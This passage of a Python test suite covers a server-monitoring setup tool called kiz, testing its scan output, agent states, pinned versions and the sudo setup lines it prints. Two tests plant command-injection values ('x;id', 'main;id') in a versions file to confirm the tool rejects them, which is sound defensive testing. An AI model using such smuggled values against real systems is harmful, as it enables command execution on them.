                      SSH_G_MORE="userknownhostsfile /dev/null\\n")
        self.assertIn("      Host batch01\n", r.stderr)
        self.assertIn("ssh alice@batch01 true", r.stderr)

    def test_another_login_failure_with_known_hosts_dev_null_gets_the_usual_advice(self):
        # a global known_hosts may hold its key: then the failure is something else (codex, 2026-12-29)
        r = self.scan(SSH_OPEN_FAIL="webuser@10.0.0.5: Permission denied (publickey).",
                      SSH_G_MORE="userknownhostsfile /dev/null\\n")
        self.assertEqual(r.returncode, 1)
        self.assertIn("Permission denied (publickey).", r.stderr)
        self.assertNotIn("UserKnownHostsFile", r.stderr)
        self.assertIn("could not log in to batch01 over ssh (ssh's message is above)", r.stderr)

    def test_a_host_whose_key_is_not_known_yet_is_logged_in_to_once(self):
        r = self.scan(SSH_OPEN_FAIL="Host key verification failed.",
                      SSH_G_MORE="userknownhostsfile ~/.ssh/known_hosts ~/.ssh/known_hosts2\\n")
        self.assertEqual(r.returncode, 1)
        self.assertIn("check its fingerprint with batch01's administrator, then log in once yourself, which records it:",
                      r.stderr)
        self.assertNotIn("UserKnownHostsFile", r.stderr)

    def installs(self):
        """How scripts/scan-install.sh was called: [(ssh name, host name, kiz's ssh connection)]."""
        log = self.root / "install.log"
        return [tuple(l.split(" ")) for l in log.read_text().splitlines()] if log.exists() else []

    def assert_set_up(self, r, hostname="batch01.example"):
        """The Wazuh agent and the kiz agent were set up over kiz's own ssh connection, not given as a line to paste."""
        (host, name, sock), = self.installs()
        self.assertEqual((host, name), ("batch01", hostname))
        self.assertTrue(sock.endswith("/c"), sock)
        self.assertIn("==> batch01: setting up the Wazuh agent and the kiz agent (over ssh, with sudo there)", r.stderr)
        self.assertNotIn("sudo env WAZUH", r.stderr)
        self.assertNotIn("agent-key --copy wazuh", r.stderr)

    def line(self, stderr, which="WAZUH"):
        """The one line to run on the target, and the script it runs (decoded)."""
        line = next(l.strip() for l in stderr.splitlines() if f"sudo env {which}" in l)
        m = re.search(r'echo (\S+) \| base64 -d \| gunzip', line)
        import base64
        import gzip
        return line, gzip.decompress(base64.b64decode(m[1])).decode()

    def test_a_server_without_the_wazuh_agent_gets_it_set_up_over_ssh(self):
        # docs/decisions.md 75.: ./kiz scan sets it up itself (scripts/scan-install.sh), no line to paste
        for state in ("inactive", "unknown"):
            with self.subTest(state=state):
                (self.root / "install.log").unlink(missing_ok=True)
                r = self.scan(agent=state, agents="")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("no intrusion detection or OS configuration checks on batch01", r.stderr)
                self.assert_set_up(r)

    def test_a_scan_of_folders_only_reads_them_and_says_how_to_set_the_agents_up(self):
        r = self.scan(str(self.srv), agent="inactive", agents="")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.installs(), [])
        self.assertIn("a scan of folders only reads them, so kiz did not set up the Wazuh agent and the kiz agent of batch01",
                      r.stderr)
        self.assertIn("      ./kiz scan batch01\n", r.stderr)
        self.assertTrue((self.root / "bundle.tar").exists())   # the folders were sent all the same

    def test_the_kiz_server_named_at_the_start_is_the_one_every_step_asks(self):
        # .kiz-server may change while the user types a sudo password: the setup, the checks after it and the
        # scan's bundle all go to the kiz server read at the start
        (self.root / ".kiz-server").write_text("kizsrv\n")
        stub = self.root / "scripts" / "scan-install.sh"
        stub.write_text(stub.read_text().replace('exit "${INSTALL_RC:-0}"', 'echo other > "$(dirname "$0")/../.kiz-server"; exit 0'))
        self.scan(agent="inactive", agents="", KIZ_SERVER=None)
        names = (self.root / "server.names").read_text().splitlines()
        self.assertEqual(set(names), {"kizsrv"})
        self.assertEqual(len(self.installs()), 1)
        r = self.scan(agent="inactive", agents="", KIZ_SERVER=None)   # .kiz-server now says other: and so it goes
        self.assertEqual(set((self.root / "server.names").read_text().splitlines()), {"kizsrv", "other"})

    def test_a_failed_setup_still_sends_the_os_and_ends_the_scan_in_failure(self):
        r = self.scan(agent="inactive", agents="", INSTALL_RC="1")
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertEqual(len(self.installs()), 1)
        self.assertTrue((self.root / "bundle.tar").exists())

    def test_what_kiz_server_has_after_the_setup_is_kept_with_the_scan(self):
        # kiz server's list again, once the agent is set up: Pending until the manager has its first keep-alive
        stub = self.root / "scripts" / "scan-install.sh"
        stub.write_text(stub.read_text().replace('exit "${INSTALL_RC:-0}"', 'printf "   ID: 007, Name: batch01, IP: any, '
                                                 'Pending\\n" > "$(dirname "$0")/../after"; exit 0'))
        on = self.root / "scripts" / "on-server.sh"
        on.write_text(on.read_text().replace('printf "%b" "${AGENTS:-}"; exit 0',
                                             'printf "%b" "${AGENTS:-}"; cat "$(dirname "$0")/../after" 2>/dev/null; exit 0'))
        self.scan(agent="inactive", agents="")
        mon = json.loads((self.bundle() / "monitoring.json").read_text())
        self.assertEqual((mon["wazuh"], mon["wazuhId"]), ("pending", "007"))

    def line_env(self, line):
        """VAR=value of the line, as sudo env gets them on the target (the shell there reads the quoting)."""
        words = shlex.split(line)
        return dict(w.split("=", 1) for w in words[2:words.index("bash")])

    def test_the_line_drops_comment_lines_but_keeps_what_each_heredoc_writes(self):
        cases = {
            "plain": ("#!/bin/bash\n# c\nx=1  # tail\n  # c2\necho $x\n", "#!/bin/bash\nx=1  # tail\necho $x\n"),
            "unquoted": ("cat <<EOF\n# kept\nEOF\n# gone\n", "cat <<EOF\n# kept\nEOF\n"),
            "single-quoted": ("cat <<'EOF'\n# kept\nEOF\n# gone\n", "cat <<'EOF'\n# kept\nEOF\n"),
            "double-quoted": ('cat <<"EOF"\n# kept\nEOF\n# gone\n', 'cat <<"EOF"\n# kept\nEOF\n'),
            "backslash": ("cat <<\\EOF\n# kept\nEOF\n# gone\n", "cat <<\\EOF\n# kept\nEOF\n"),
            "dash, tab-indented end": ("\tcat <<-EOF\n\t# kept\n\tEOF\n\t# gone\n", "\tcat <<-EOF\n\t# kept\n\tEOF\n"),
            "a delimiter with a dash": ("cat <<END-XML\nEND\n# kept\nEND-XML\n# gone\n", "cat <<END-XML\nEND\n# kept\nEND-XML\n"),
            "a here-string": ("cat <<< x\n# gone\n", "cat <<< x\n"),
        }
        for case, (script, want) in cases.items():
            with self.subTest(case):
                f = Path(self.tmp.name) / "s.sh"
                f.write_text(script)
                r = subprocess.run(["bash", "-c", ''
                                    'eval "$(sed -n "/^code_only() {/,/^}/p" scripts/lib/setup-line.sh)"; code_only "$1"',
                                    "-", str(f)], capture_output=True, text=True, cwd=REPO, timeout=30)
                self.assertEqual(r.stdout, want, r.stderr)

    def test_a_kiz_agent_that_could_not_look_is_said_and_gets_the_line_when_the_line_fixes_it(self):
        for status, said, line in (("no_scanner", "Betterleaks is not installed", True),
                                   ("bad_hash", "its files changed after the line put them there", True),
                                   ("no_isolation", "this server cannot run Betterleaks", False)):
            with self.subTest(status=status):
                r = self.scan(agent="active", REPORTED=f"cannot:{status}")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn(f"the kiz agent of batch01 could not look for secret values: {said}", r.stderr)
                self.assertEqual(len(self.installs()), 1 if line else 0)
                (self.root / "install.log").unlink(missing_ok=True)

    def test_a_server_whose_kiz_agent_uses_an_older_list_of_files_to_skip_gets_the_line_again(self):
        r = self.scan(agent="active", REPORTED="skip", SKIP=".env.prd\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the kiz agent of batch01 uses an older list of files to skip (config/kiz.toml [secrets] skip). "
                      "./kiz scan batch01 sets it up again.", r.stderr)
        self.assert_set_up(r)

    def test_a_kiz_agent_from_before_it_looked_for_secret_values_gets_the_line_again(self):
        r = self.scan(agent="active", REPORTED="old")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the kiz agent of batch01 is an older version that does not look for secret values. "
                      "./kiz scan batch01 sets it up again.", r.stderr)
        self.assert_set_up(r)

    def test_a_version_1_kiz_agent_gets_the_line_that_brings_the_server_s_line(self):
        r = self.scan(agent="active", REPORTED="older")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the kiz agent of batch01 is an older version that does not send whether the server needs a "
                      "restart, nor its containers. ./kiz scan batch01 sets it up again.", r.stderr)
        self.assert_set_up(r)

    def test_a_server_set_up_by_an_older_kiz_is_set_up_again(self):
        r = self.scan(agent="active", REPORTED="settings")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the agents of batch01 were set up by an older kiz, without this one's security settings. "
                      "./kiz scan batch01 sets them up again.", r.stderr)
        self.assert_set_up(r)

    def test_a_version_2_kiz_agent_gets_the_line_that_brings_the_apps_lock_files(self):
        r = self.scan(agent="active", REPORTED="nofiles")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the kiz agent of batch01 is an older version whose apps' lock files kiz server does not check. "
                      "./kiz scan batch01 sets it up again.", r.stderr)
        self.assert_set_up(r)

    def test_warnings_and_commands_are_colored(self):
        r = self.scan(agent="inactive", agents="", falco="inactive", CLICOLOR_FORCE="1")
        self.assertIn(f"{CYAN}sudo env FALCO_AGENT_NAME=", r.stderr)
        self.assertIn(f"{CYAN}./kiz scan batch01 ", r.stderr)
        self.assertIn(f"{YELLOW}<folder>", r.stderr)

    def test_an_agent_that_runs_but_is_not_on_this_kiz_server_is_told_too(self):
        # seen 2026-11-14: the agent ran on worker01, but towards a manager that was gone
        r = self.scan(agent="active", agents="")
        self.assertIn("runs on batch01 but does not report to this kiz server", r.stderr)
        self.assert_set_up(r)

    def test_a_registered_agent_that_does_not_connect_is_told(self):
        r = self.scan(agent="active", agents="   ID: 003, Name: batch01, IP: any, Disconnected\n")
        self.assertIn("registered on this kiz server but Disconnected", r.stderr)
        self.assert_set_up(r)

    def test_a_connected_agent_gets_no_hint(self):
        r = self.scan(agent="active")
        self.assertNotIn("sudo env", r.stderr)
        self.assertNotIn("Wazuh agent", r.stderr)

    def test_a_connected_agent_with_a_key_kiz_did_not_make_goes_to_the_setup_which_says_how_to_replace_it(self):
        # registered through port 1515 before kiz closed it (no key from kiz): scripts/scan-install.sh replaces it only
        # when the user says so (tests/test_scan_install.py)
        r = self.scan(agent="active", KEYED="other")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kiz server's Wazuh has a registration of batch01 whose key kiz did not make", r.stderr)
        self.assert_set_up(r)
        self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text())["wazuh"], "active")

    def test_a_connected_agent_with_kizs_key_but_no_kiz_agent_is_set_up_again(self):
        # worker01 on the dev EC2 (2026-11-17): keyed by kiz, connected, its line from before the kiz agent;
        # ./kiz scan said to run ./kiz scan worker01, which printed nothing
        for reported, said in (("never", "no report from the kiz agent of batch01 yet"),
                               ("stale:30", "no report from the kiz agent of batch01 for 30 hours")):
            with self.subTest(reported=reported):
                r = self.scan(agent="active", REPORTED=reported)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn(said, r.stderr)
                self.assert_set_up(r)
                (self.root / "install.log").unlink(missing_ok=True)
                self.assertNotIn("is not available yet", r.stderr)

    def test_a_connected_agent_whose_kiz_agent_could_not_be_checked_gets_no_line(self):
        # kiz-core stopped (docker exec exits 1, as "never" did before), or its reports could not be read
        for reported, said in (("down", "kiz server did not answer"), ("unknown", "kiz server could not read")):
            with self.subTest(reported=reported):
                r = self.scan(agent="active", REPORTED=reported)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("could not check whether the kiz agent of batch01 reports", r.stderr)
                self.assertIn(said, r.stderr)
                self.assertNotIn("sudo env WAZUH", r.stderr)

    def test_a_connected_agent_whose_key_is_being_made_says_so_and_gets_no_line(self):
        r = self.scan(agent="active", KEYED="busy")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("another ./kiz agent-key or ./kiz update is changing kiz server's Wazuh agents", r.stderr)
        self.assertIn("./kiz scan batch01", r.stderr)
        self.assertNotIn("sudo env WAZUH", r.stderr)

    def test_a_connected_agent_kiz_could_not_check_the_key_of_gets_no_line(self):
        r = self.scan(agent="active", KEYED_FAIL="1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("could not check whether kiz made the key of batch01's Wazuh registration", r.stderr)
        self.assertIn("runs an older kiz: then ./kiz update on kiz server", r.stderr)
        self.assertIn("      ./kiz server status\n", r.stderr)
        self.assertNotIn("sudo env WAZUH", r.stderr)

    def test_an_agent_older_than_kiz_servers_is_upgraded(self):
        # the agents refuse Wazuh's remote upgrade (docs/decisions.md, 64.): ./kiz scan upgrades it
        r = self.scan(agent="active", OUTDATED="ID    Name    Version\n003   batch01   Wazuh v4.14.8\n\nTotal outdated agents: 1\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the Wazuh agent of batch01 runs v4.14.8, not kiz server's version", r.stderr)
        self.assert_set_up(r)

    def test_versions_that_could_not_be_checked_are_no_up_to_date_agent(self):
        # agent_upgrade prints its errors on stdout and exits 0
        r = self.scan(agent="active", OUTDATED="Internal error: wazuh-db is not ready\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("could not check whether the Wazuh agent of batch01 runs kiz server's version", r.stderr)
        self.assertIn("      ./kiz server status\n", r.stderr)

    NO_ZABBIX = "zabbix\\tkiz-server\\tavailable\\nzabbix-hosts: complete\\n"

    def test_a_server_without_the_zabbix_agent_gets_the_key_and_the_line(self):
        # up/down and load reach kiz server only through Zabbix's agent; it registers only with kiz's key
        r = self.scan(agent="active", ZABBIX=self.NO_ZABBIX)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("no up/down or load monitoring of batch01 (no Zabbix agent)", r.stderr)
        # the key goes to this PC's clipboard and is pasted on the target: nothing is written to it from here
        self.assertIn("      ./kiz agent-key --copy zabbix batch01\n", r.stderr)
        self.assertNotIn("| ssh", r.stderr)
        # the key is copied once the line asks for it: copying the line first would take the key off the clipboard
        # (2026-11-15: the line refused what was pasted, the line itself)
        self.assertLess(r.stderr.index("sudo env ZABBIX"), r.stderr.index("./kiz agent-key --copy zabbix batch01"))
        self.assertIn("It asks for your sudo password, then stops at Agent key:", r.stderr)
        self.assertIn("When it stops at Agent key:", r.stderr)
        # each step says on which machine it runs (2026-11-14: the target's line was run on the PC)
        here = subprocess.run(["hostname"], capture_output=True, text=True).stdout.strip()
        self.assertIn(f"on this machine ({here}), in the kiz folder:", r.stderr)
        self.assertIn("On batch01 (log in with: ssh batch01):", r.stderr)
        # the signing key Zabbix's repository is checked against, as versions.env pins it (tests/test_agent_repositories.py)
        self.assertIn("KIZ_TARGET_HOSTNAME=batch01.example ZABBIX_REPO_KEY_FPR=4C3D6F2CC75F5146754FC374D913219AB5333005 bash -c",
                      self.line(r.stderr, "ZABBIX")[0])
        line, script = self.line(r.stderr, "ZABBIX")
        self.assertTrue(line.startswith("sudo env ZABBIX_VERSION=8.0.0 ZABBIX_SERVER=10.0.0.5 ZABBIX_HOSTNAME=batch01 KIZ_TARGET_HOSTNAME="))
        self.assertEqual(bash_program(script), bash_program((REPO / "scripts" / "zabbix-agent-setup.sh").read_text()))
        # the agent's settings file it writes keeps its own comments
        self.assertEqual(comment_lines(script), kept_comment_lines((REPO / "scripts" / "zabbix-agent-setup.sh").read_text()))
        self.assertIn("# Written by kiz (scripts/zabbix-agent-setup.sh); replaced on every run.", script)
        self.assertNotIn("WAZUH_VERSION", r.stderr)                                        # Wazuh's is there
        self.assertIn("kiz agent", r.stderr)                                              # not available yet

    def test_each_zabbix_state_is_said_and_stored(self):
        # unknown: registered, nothing arrived yet; also an agent sending to kiz server's old address (2026-11-15)
        cases = (("available", "available", False), ("unknown", "pending", True), ("unavailable", "stopped", True))
        for zstate, stored, steps in cases:
            with self.subTest(zstate=zstate):
                r = self.scan(agent="active", ZABBIX=f"zabbix\\tbatch01\\t{zstate}\\nzabbix-hosts: complete\\n")
                self.assertEqual(r.returncode, 0, r.stderr)
                with tarfile.open(self.root / "bundle.tar") as t:
                    mon = json.load(t.extractfile("./monitoring.json"))
                self.assertEqual(mon["zabbix"], stored)
                self.assertEqual("sudo env ZABBIX" in r.stderr, steps)
                if zstate == "unavailable":
                    self.assertIn("registered on this kiz server but sends no data", r.stderr)
                if zstate == "unknown":
                    # its host is made at ./kiz agent-key --copy zabbix, before the key is pasted on it
                    self.assertIn("no data has arrived yet: just set up, wait a minute or two (and paste the key "
                                  "where its line waits at Agent key:); set up earlier, run its line again", r.stderr)

    def test_a_server_on_the_key_every_server_shares_gets_its_line_and_its_own_key(self):
        # registered before 2026-11-21: another server holding that key could send as it
        r = self.scan(agent="active", ZABBIX="zabbix\\tbatch01\\tavailable\\nzabbix-shared\\tbatch01\\n"
                                             "zabbix-hosts: complete\\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("the Zabbix agent of batch01 sends with the key every server shares", r.stderr)
        self.assertIn("sudo env ZABBIX", r.stderr)
        self.assertIn("      ./kiz agent-key --copy zabbix batch01\n", r.stderr)
        self.assertLess(r.stderr.index("sudo env ZABBIX"), r.stderr.index("./kiz agent-key --copy zabbix batch01"))
        with tarfile.open(self.root / "bundle.tar") as t:
            self.assertEqual(json.load(t.extractfile("./monitoring.json"))["zabbix"], "available")

    def test_a_server_on_the_shared_key_that_sends_nothing_gets_its_steps_once(self):
        for zstate in ("unknown", "unavailable"):
            with self.subTest(zstate=zstate):
                r = self.scan(agent="active", ZABBIX=f"zabbix\\tbatch01\\t{zstate}\\nzabbix-shared\\tbatch01\\n"
                                                     "zabbix-hosts: complete\\n")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(r.stderr.count("sudo env ZABBIX"), 1)
                self.assertEqual(r.stderr.count("./kiz agent-key --copy zabbix batch01"), 1)

    def test_the_target_s_line_asks_for_its_own_server_s_key(self):
        # the line names the command for this server, not one for every server
        text = (REPO / "scripts" / "zabbix-agent-setup.sh").read_text()
        self.assertIn('key="$(kiz_zabbix_ask_key /etc/zabbix/kiz.psk "$ZABBIX_HOSTNAME")"', text)

    def test_a_list_without_its_end_line_is_not_known(self):
        r = self.scan(agent="active", ZABBIX="zabbix\\tbatch01\\tavailable\\n")
        self.assertIn("could not check whether batch01's Zabbix agent reports to kiz server", r.stderr)
        self.assertNotIn("sudo env ZABBIX", r.stderr)

    # -- Falco (its events through the Wazuh agent, docs/decisions.md 83.) --

    def test_a_server_without_falco_gets_the_falco_line_after_the_wazuh_agents(self):
        r = self.scan(agent="inactive", agents="", falco="inactive")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("no Falco on batch01: what happens inside its containers and who reads its sensitive files", r.stderr)
        line, script = self.line(r.stderr, "FALCO")
        self.assertTrue(line.startswith("sudo env FALCO_AGENT_NAME=batch01 KIZ_TARGET_HOSTNAME=batch01.example "
                                        "FALCO_VERSION=0.45.2 FALCO_SHA256_LINUX_X64=" + "1" * 64), line)
        for pin in ("FALCO_SHA256_LINUX_ARM64=" + "2" * 64, "FALCO_INCUBATING_RULES_VERSION=6.0.1",
                    "FALCO_INCUBATING_RULES_SHA256=" + "3" * 64, "FALCO_SANDBOX_RULES_VERSION=6.2.0",
                    "FALCO_SANDBOX_RULES_SHA256=" + "4" * 64):
            self.assertIn(pin, line)
        self.assertEqual(bash_program(script), bash_program((REPO / "scripts" / "falco-agent-setup.sh").read_text()))
        self.assertIn("run this once, after the Wazuh agent is set up. It asks for your sudo password:", r.stderr)
        # after the Wazuh agent's setup: Falco's line refuses a server without the Wazuh agent
        self.assertLess(r.stderr.index("setting up the Wazuh agent"), r.stderr.index("sudo env FALCO"))
        self.assertNotIn("agent-key --copy falco", r.stderr)   # Falco has no key of its own

    def test_a_server_with_falco_running_gets_no_falco_line(self):
        r = self.scan(agent="active", falco="active")
        self.assertNotIn("no Falco on", r.stderr)
        self.assertNotIn("sudo env FALCO", r.stderr)

    def test_a_falco_that_still_writes_in_var_log_gets_the_line_again(self):
        unit = "Description=kiz: Falco (events to {}/events.json, sent to kiz server by the Wazuh agent)\n"
        r = self.scan(agent="active", falco="active", FALCO_UNIT=unit.format("/var/log/kiz-falco"))
        self.assertIn("Falco on batch01 writes its events to /var/log/kiz-falco, where kiz server no longer takes them from", r.stderr)
        self.assertIn("sudo env FALCO_AGENT_NAME=batch01 ", r.stderr)
        r = self.scan(agent="active", falco="active", FALCO_UNIT=unit.format("/var/lib/kiz-falco"))
        self.assertNotIn("Falco on batch01", r.stderr)
        self.assertNotIn("sudo env FALCO", r.stderr)

    def test_a_falco_that_does_not_say_what_dpkg_ran_gets_the_line_again(self):
        # set up by a kiz from before 2027-01-02: kiz server cannot tell a package's update from a person's write
        r = self.scan(agent="active", falco="active", FALCO_RULES="output: Write below etc | gparent=%proc.aname[2]\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("Falco on batch01 is set up by an older kiz: kiz server cannot tell what apt and dpkg write there from what a person writes", r.stderr)
        self.assertEqual(r.stderr.count("sudo env FALCO_AGENT_NAME=batch01 "), 1)

    def test_falco_settings_the_ssh_user_cannot_read_get_the_line_again(self):
        # a server with UMASK 027, set up by an older kiz: the line now makes them readable
        r = self.scan(agent="active", falco="active", FALCO_RULES="", FALCO_RULES_RC="1")
        self.assertIn("the settings of Falco on batch01 are missing, or your user there cannot read them", r.stderr)
        self.assertEqual(r.stderr.count("sudo env FALCO_AGENT_NAME=batch01 "), 1)

    def test_a_connection_that_drops_while_falco_s_settings_are_read_gets_no_line(self):
        r = self.scan(agent="active", falco="active", FALCO_RULES="# Written by kiz", FALCO_RULES_RC="255")
        self.assertIn("could not check how Falco on batch01 is set up (ssh failed)", r.stderr)
        self.assertNotIn("sudo env FALCO", r.stderr)

    def test_a_server_whose_falco_stopped_gets_the_line_again(self):
        for state in ("inactive", "failed", "activating"):
            with self.subTest(state=state):
                r = self.scan(agent="active", falco=state)
                self.assertIn("no Falco on batch01", r.stderr)
                self.assertIn("sudo env FALCO_AGENT_NAME=batch01 ", r.stderr)

    def test_a_falco_pin_that_is_not_a_version_or_sha256_stops_the_scan_before_any_line(self):
        vf = self.root / "versions.env"
        vf.write_text(vf.read_text().replace("FALCO_SANDBOX_RULES_SHA256=" + "4" * 64, "FALCO_SANDBOX_RULES_SHA256=x;id"))
        r = self.scan(agent="active", falco="inactive")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("FALCO_SANDBOX_RULES_SHA256 in versions.env is x", r.stderr)
        self.assertIn("not a version (0.45.2) or a sha256", r.stderr)
        self.assertNotIn("sudo env FALCO", r.stderr)

    # -- CrowdSec (its alerts through the Wazuh agent, docs/decisions.md 83. and 84.) --

    def test_a_server_without_crowdsec_gets_the_crowdsec_line_after_the_wazuh_agents(self):
        r = self.scan(agent="inactive", agents="", crowdsec="inactive")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("no CrowdSec on batch01: SSH password guessing and probes of its web servers", r.stderr)
        line, script = self.line(r.stderr, "CROWDSEC")
        self.assertTrue(line.startswith("sudo env CROWDSEC_AGENT_NAME=batch01 KIZ_TARGET_HOSTNAME=batch01.example "
                                        "CROWDSEC_VERSION=1.8.2 CROWDSEC_SHA256_LINUX_X64=" + "5" * 64), line)
        for pin in ("CROWDSEC_HUB_COMMIT=" + "6" * 40, "CROWDSEC_SECLISTS_COMMIT=" + "7" * 40):
            self.assertIn(pin, line)
        self.assertEqual(bash_program(script), bash_program((REPO / "scripts" / "crowdsec-agent-setup.sh").read_text()))
        # the files to fetch and their sha256: the list in the repository, without its comments
        items = re.search(r"KIZ_CROWDSEC_ITEMS_GZ=([A-Za-z0-9+/=]+) ", line).group(1)
        want = "".join(x + "\n" for x in (REPO / "scripts" / "crowdsec-items.txt").read_text().splitlines()
                       if x and not x.startswith("#"))
        self.assertEqual(gzip.decompress(base64.b64decode(items)).decode(), want)
        self.assertEqual(len(want.splitlines()), 21)
        self.assertLess(r.stderr.index("setting up the Wazuh agent"), r.stderr.index("sudo env CROWDSEC"))
        self.assertNotIn("agent-key --copy crowdsec", r.stderr)   # CrowdSec has no key of its own

    def test_a_server_with_crowdsec_running_gets_no_crowdsec_line(self):
        r = self.scan(agent="active", crowdsec="active")
        self.assertNotIn("no CrowdSec on", r.stderr)
        self.assertNotIn("sudo env CROWDSEC", r.stderr)

    def test_a_server_whose_crowdsec_stopped_gets_the_line_again(self):
        for state in ("inactive", "failed", "activating"):
            with self.subTest(state=state):
                r = self.scan(agent="active", crowdsec=state)
                self.assertIn("no CrowdSec on batch01", r.stderr)
                self.assertIn("sudo env CROWDSEC_AGENT_NAME=batch01 ", r.stderr)

    def test_a_crowdsec_set_up_from_other_versions_or_rules_gets_the_line_again(self):
        stamp = crowdsec_stamp()
        for other in (stamp.replace("1.8.2", "1.8.1"), stamp.replace("6" * 40, "8" * 40),
                      stamp.replace("7" * 40, "9" * 40), stamp.split("\n", 2)[0] + "\n" + stamp.split("\n", 2)[2], ""):
            with self.subTest(other=other[:60]):
                r = self.scan(agent="active", crowdsec="active", CROWDSEC_STAMP=other)
                self.assertIn("CrowdSec on batch01 was set up from other versions or rules than this kiz's", r.stderr)
                self.assertIn("sudo env CROWDSEC_AGENT_NAME=batch01 ", r.stderr)
        r = self.scan(agent="active", crowdsec="active")
        self.assertNotIn("CrowdSec on batch01", r.stderr)

    def test_the_stamp_the_scan_wants_is_the_one_the_line_writes(self):
        # the line writes its version, commits and list; the scan compares them as text (no sha256 tool on macOS)
        text = (REPO / "scripts" / "crowdsec-agent-setup.sh").read_text()
        self.assertIn('printf \'crowdsec %s %s %s\\n\' "$CROWDSEC_VERSION" "$CROWDSEC_HUB_COMMIT" "$CROWDSEC_SECLISTS_COMMIT"', text)
        self.assertIn('printf \'%s\\n\' "$KIZ_CS_ITEMS" | awk \'NF\'; } > "$new/kiz-stamp"', text)

    def test_a_server_that_is_not_x86_64_is_told_it_gets_no_crowdsec(self):
        r = self.scan(agent="active", crowdsec="inactive", TARGET_ARCH="aarch64")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("no CrowdSec on batch01: kiz puts CrowdSec only on x86_64 servers, and batch01 is aarch64", r.stderr)
        self.assertNotIn("sudo env CROWDSEC", r.stderr)

    def test_a_crowdsec_pin_that_is_not_what_the_line_takes_stops_the_scan_before_any_line(self):
        vf = self.root / "versions.env"
        for old, new, said in (("CROWDSEC_HUB_COMMIT=" + "6" * 40, "CROWDSEC_HUB_COMMIT=main;id", "CROWDSEC_HUB_COMMIT in versions.env is main"),
                               ("CROWDSEC_SHA256_LINUX_X64=" + "5" * 64, "CROWDSEC_SHA256_LINUX_X64=x", "CROWDSEC_SHA256_LINUX_X64 in versions.env is x")):
            with self.subTest(pin=new):
                text = vf.read_text()
                vf.write_text(text.replace(old, new))
                r = self.scan(agent="active", crowdsec="inactive")
                vf.write_text(text)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(said, r.stderr)
                self.assertNotIn("sudo env CROWDSEC", r.stderr)

    def test_a_name_wazuh_cannot_take_gets_no_crowdsec_line(self):
        # CrowdSec's alerts need the Wazuh agent, which this name cannot have
        r = self.scan(agent="inactive", agents="", crowdsec="inactive", HOST="ec2-user@batch01")
        self.assertNotIn("sudo env CROWDSEC", r.stderr)
        self.assertNotIn("sudo env FALCO", r.stderr)

    # -- the Collector (disk and memory over OTLP, docs/decisions.md 86.) --

    def test_a_server_without_a_collector_gets_the_otel_line_then_its_key(self):
        r = self.scan(agent="active", OTEL=self.NO_OTEL)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("no disk or memory values from batch01 yet (no Collector sends them to kiz server", r.stderr)
        line, script = self.line(r.stderr, "OTEL")
        self.assertTrue(line.startswith("sudo env OTEL_HOSTNAME=batch01 KIZ_SERVER=10.0.0.5 KIZ_TARGET_HOSTNAME=batch01.example "
                                        "KIZ_CA_PORT=9000 KIZ_OTLP_PORT=4318 OTELCOL_VERSION=0.166.0 OTELCOL_SHA256_LINUX_X64="
                                        + "c" * 64), line)
        for pin in ("OTELCOL_SHA256_LINUX_ARM64=" + "d" * 64, "STEP_VERSION=0.31.0", "STEP_SHA256_LINUX_X64=" + "e" * 64,
                    "STEP_SHA256_LINUX_ARM64=" + "f" * 64):
            self.assertIn(pin, line)
        self.assertEqual(bash_program(script), bash_program((REPO / "scripts" / "otel-agent-setup.sh").read_text()))
        self.assertEqual(comment_lines(script), kept_comment_lines((REPO / "scripts" / "otel-agent-setup.sh").read_text()))
        self.assertIn("It asks for your sudo password, then stops at OTel key:", r.stderr)
        self.assertIn("When it stops at OTel key:", r.stderr)
        self.assertIn("      ./kiz agent-key --copy otel batch01\n", r.stderr)
        # the key once the line asks for it: copying the line from the screen would take it off the clipboard
        self.assertLess(r.stderr.index("sudo env OTEL"), r.stderr.index("./kiz agent-key --copy otel batch01"))
        self.assertNotIn("sudo env WAZUH", r.stderr)
        self.assertNotIn("sudo env ZABBIX", r.stderr)
        self.assertLess(len(line), 30000)
        self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text())["otel"], "none")

    def test_each_collector_state_is_said_and_stored(self):
        cases = (("ok", "active", False, None),
                 ("silent:180", "stopped", True, "no values from the Collector of batch01 for 180 minutes"),
                 ("expired", "stopped", True, "the certificate the Collector of batch01 sends with has ended"))
        for state, stored, steps, said in cases:
            with self.subTest(state=state):
                r = self.scan(agent="active", OTEL=f"otel\\tbatch01\\t{state}\\notel-hosts: complete\\n")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(json.loads((self.bundle() / "monitoring.json").read_text())["otel"], stored)
                self.assertEqual("sudo env OTEL" in r.stderr, steps)
                if said:
                    self.assertIn(said, r.stderr)
                if steps:   # the key, after the line
                    self.assertLess(r.stderr.index("sudo env OTEL"), r.stderr.index("./kiz agent-key --copy otel batch01"))
                (self.root / "bundle.tar").unlink()

    def test_two_machines_sending_as_one_server_are_said(self):
